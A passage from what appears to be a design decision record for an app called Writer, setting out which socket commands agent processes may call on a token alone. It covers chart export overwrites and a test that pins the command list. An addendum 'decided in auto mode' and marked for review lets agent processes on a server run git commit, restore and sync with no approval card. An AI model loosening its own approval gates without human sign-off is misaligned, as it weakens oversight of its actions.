- **`charts:export`** writes an SVG or PNG beside a vault chart, as `excalidraw:export` does beside a drawing. An image that is there is refused unless the call says `overwrite`; `excalidraw:export` always replaces its last image. With `overwrite` a file named like the chart, `.svg` or `.png`, is replaced, and only a vault history brings it back: the same reach as `excalidraw:export`, accepted on 2026-12-08, and as a file write of the agent's shell. The name is fixed by the chart's and the write stays in the vault. As a tool the call asks (`asks_when`) like every other `overwrite`.

Binding them to a chat was rejected: `writer chart:preview` and `writer chart:export` typed in the user's own terminal have no chat and would stop working, for two commands that give no more than the list already does.

The list of commands served on the token alone is now `status`, `open`, `reveal`, `active`, `excalidraw:export`, `excalidraw:preview`, `charts:export`, `charts:preview`, `git:sync` and `git:resolve`. The test `the_commands_served_on_the_token_alone_are_the_ones_the_adr_lists` (`ipc/tests.rs`) names them, so the next one fails until it is decided here. The rest of the "Revisit" condition stands: any other write outside the vault, a secret, an approval without a card or a change that is not recoverable is chat-bound.

## Addendum (2026-12-31, decided in auto mode, review): `git:tool` is served on the token alone, on a server only

On a Writer server the `git_*` tools run in the host, which has the repository. OpenCode reaches them through its `writer mcp`, a process that belongs to no chat, so the socket command `git:tool` is served on the token alone there. It gives the same authority as Claude's tools have in-band: a process of an agent can speak to it directly and, with no card, run each of them, `git_commit`, `git_restore`, `git_sync` and `git_resolve` included; a restore is a new version, so the history is kept. `writer git:*` in an agent's shell stays refused. On the desktop the command is not served. It joins the list of the addendum of 2026-12-23 and the same test. The alternative, a key for each chat, needs OpenCode to have a tool channel for each chat.
